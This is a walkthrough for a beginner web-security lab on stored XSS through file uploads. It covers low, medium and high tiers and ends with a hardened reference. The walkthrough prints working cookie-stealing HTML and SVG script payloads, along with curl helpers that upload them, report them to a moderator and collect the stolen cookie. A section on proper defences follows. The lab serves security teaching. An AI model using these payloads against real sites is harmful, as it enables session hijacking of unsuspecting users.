# Lab 13 — Content-Type Bypass ("Pixelvault") · Full Walkthrough

> Beginner-friendly. Each tier is solvable; `impossible` is the secure reference with no bypass.
> The flag is `FLAG{...}` (per-instance random). Placeholders below read `FLAG{...}`.

---

## 1. The concept (in plain words)

Pixelvault is an image host. You upload pictures; you can also **report** one to a **moderator**,
who opens it in their browser to review it. Two facts combine into a bug:

1. Your uploads are **served back on the same website** (`/u/<id>`), and
2. the moderator, while reviewing, is **logged in** — their browser holds a session **cookie**.

If you can upload a file that the browser treats as a **web page or script** instead of a picture,
then when the moderator opens it, *your* code runs **inside Pixelvault's origin** — so it can read
the moderator's `document.cookie` and send it to you. That's **stored XSS via file upload**, and the
thing standing in your way is the site's **file-type check**. Beating that check is "content-type
bypass".

**Analogy:** a gallery says "photos only". You hand them a framed photo that's secretly a working
TV. They hang it on their wall (it looked like a photo), and now it plays your video in their house.
An **SVG** is exactly that: a real image format that can also contain `<script>`.

The flag is the moderator's cookie. You steal it by beaconing `document.cookie` to `/collect`, then
read it from the **Moderation monitor** (`/api/collected`).

## 2. The key technique

Upload **active content** and get the site to serve it as such, then report it so the moderator's
browser runs it:

```html
<script>new Image().src='/collect?c='+encodeURIComponent(document.cookie)</script>
```

or, wrapped so it counts as an image:

```xml
<svg xmlns="http://www.w3.org/2000/svg"><script>new Image().src='/collect?c='+encodeURIComponent(document.cookie)</script></svg>
```

Each tier just changes how hard it is to get that past the upload filter.

## 3. Setup

1. Launch Lab 13 and open the lab URL. Sign in with **`demo` / `demo123`**.
2. The uploader has a drag-and-drop dropzone and a **"Craft a raw upload"** panel where you set the
   **file name**, the **Content-Type**, and the **body** — that's your attacker toolkit. After
   uploading, your file appears in the gallery with a **Report to moderator** button. The
   **Moderation monitor** on the right shows anything beaconed back.
3. Terminal users: log in, then POST to `/api/upload`. The endpoint takes a multipart `file` field
   **or** a raw body whose HTTP `Content-Type` header is the "claimed type":

   ```bash
   B="http://localhost:XXXXX"
   curl -s -c jar -X POST "$B/api/login" -H 'content-type: application/json' \
     --data '{"username":"demo","password":"demo123"}'
   ```

   The exploit loop is always: **upload → grab the `id` → report it → read `/api/collected`.**

   ```bash
   upload() { # filename content-type body
     printf '%s' "$3" > /tmp/p
     curl -s -b jar -H "content-type: $2" --data-binary @/tmp/p "$B/api/upload?filename=$1"; }
   report() { curl -s -b jar -H 'content-type: application/json' --data "{\"id\":\"$1\"}" "$B/api/report"; }
   loot()   { curl -s -b jar "$B/api/collected"; }
   ```

## 4. Low — no type check

**What's going on:** anything you upload is stored, and `/u/:id` serves it by file extension — so a
`.html` file is served as `text/html` and runs as a page.

**Browser way:** open **Craft a raw upload**, set file name `pwn.html`, Content-Type `text/html`,
body:

```html
<script>new Image().src='/collect?c='+encodeURIComponent(document.cookie)</script>
```

Upload → in the gallery click **Report to moderator** → watch the **Moderation monitor**: the
moderator's `flag=FLAG{...}` cookie appears, and the FlagBanner lights.

**Terminal way:**

```bash
r=$(upload pwn.html text/html '<script>new Image().src="/collect?c="+encodeURIComponent(document.cookie)</script>')
id=$(printf '%s' "$r" | grep -oE '"id":"[a-f0-9]+"' | cut -d'"' -f4); report "$id"; sleep 1; loot
# {"ok":true,"hits":[{"at":...,"value":"flag=FLAG{...}"}]}
```

**Lesson:** never serve user uploads as active content; never trust the extension.

## 5. Medium — MIME check (trusts your Content-Type)

**What's going on:** the app now rejects anything whose **claimed** Content-Type isn't `image/*`.
So `text/html` is refused:

```bash
upload pwn.html text/html '<script>…</script>'
# {"ok":false,"message":"Only image uploads are accepted — the Content-Type was \"text/html\"."}
```

But it **believes the Content-Type you send** and serves the file back with it. The trick: **SVG is
`image/svg+xml` — an image type (so it passes) that is also active content (so it runs script).**

**Browser way:** Craft a raw upload → file name `pwn.svg`, Content-Type `image/svg+xml`, body:

```xml
<svg xmlns="http://www.w3.org/2000/svg"><script>new Image().src='/collect?c='+encodeURIComponent(document.cookie)</script></svg>
```

Upload → Report → the cookie lands in the monitor.

**Terminal way:**

```bash
r=$(upload pwn.svg image/svg+xml '<svg xmlns="http://www.w3.org/2000/svg"><script>new Image().src="/collect?c="+encodeURIComponent(document.cookie)</script></svg>')
id=$(printf '%s' "$r" | grep -oE '"id":"[a-f0-9]+"' | cut -d'"' -f4); report "$id"; sleep 1; loot
```

**Lesson:** the `Content-Type` header is attacker-controlled — never trust it. And an "images only"
allowlist that includes SVG still allows active content.

## 6. High — full file analysis (magic bytes)

**What's going on:** the server now **ignores your claimed type and inspects the real bytes**
(magic numbers), only accepting recognized images, and serves the **detected** type with
`X-Content-Type-Options: nosniff`. Forging the header no longer works — a lie is caught:

```bash
upload pwn.svg image/svg+xml '<script>…</script>'    # HTML body, claimed as SVG
# {"ok":false,"message":"File content is not a recognized image (analysed as \"text/html\")."}
```

But **SVG is genuinely recognized as an image** (it *is* a valid vector image), so a real SVG passes
the byte analysis — and still executes. The **same SVG payload from medium works**:

```bash
r=$(upload logo.svg image/svg+xml '<svg xmlns="http://www.w3.org/2000/svg"><script>new Image().src="/collect?c="+encodeURIComponent(document.cookie)</script></svg>')
id=$(printf '%s' "$r" | grep -oE '"id":"[a-f0-9]+"' | cut -d'"' -f4); report "$id"; sleep 1; loot
```

(`nosniff` only stops the browser from *guessing* a type — it doesn't help here, because
`image/svg+xml` is the correct type and it is inherently active.)

**Lesson:** even correct type detection isn't enough while SVG is on the allowlist. SVG uploads that
are ever **served inline** are XSS.

## 7. Impossible — the real fix

Set the tier to `impossible` and every payload above is rejected at upload:

```bash
upload logo.svg image/svg+xml '<svg …>'    # {"ok":false,"message":"Only PNG, JPEG and GIF images are accepted."}
```

What changed — defense in depth, each layer independently sufficient:

- **Allowlist inert raster types only** (PNG/JPEG/GIF), verified by **magic bytes** — SVG and HTML
  are refused.
- Every accepted upload is served **inertly**: `Content-Disposition: attachment` +
  `Content-Type: application/octet-stream` + `X-Content-Type-Options: nosniff` + a sandbox CSP, so
  the browser downloads it instead of rendering it.
- The moderator's session cookie is **HttpOnly**, so even a hypothetical script couldn't read it.
- (Best practice beyond this lab: serve user uploads from a **separate origin/domain**, so even
  active content can't touch the app's cookies or DOM.)

The lesson in one line: **an uploaded file is untrusted content — allow only inert types, serve it as
a download from an isolated origin, and keep session cookies HttpOnly.**

## 8. Glossary

- **Content-Type / MIME type** — the label telling the browser how to interpret a response
  (`image/png`, `text/html`, `image/svg+xml`). The upload's *claimed* type (a header you send) is not
  trustworthy; the *real* type must be derived from the bytes.
- **Magic bytes** — a file's leading signature (PNG `89 50 4E 47`, JPEG `FF D8 FF`, GIF `GIF89a`) used
  to identify its true type regardless of extension or claimed MIME.
- **MIME sniffing** — a browser guessing a response's type from its content; `X-Content-Type-Options:
  nosniff` disables it.
- **SVG** — Scalable Vector Graphics: a valid *image* format that is XML and can contain `<script>` /
  event handlers, so it executes when rendered inline. The recurring trap in this lab.
- **Stored XSS** — a script you plant that is stored server-side and runs later in a victim's browser
  (here, the moderator's) on the app's origin.
- **HttpOnly cookie** — a cookie the browser hides from JavaScript (`document.cookie`), blocking
  cookie theft via XSS.
- **Allowlist vs denylist** — permit only known-safe types (raster images) versus trying to block
  known-bad ones. Allowlisting inert types is the correct approach for uploads.
```
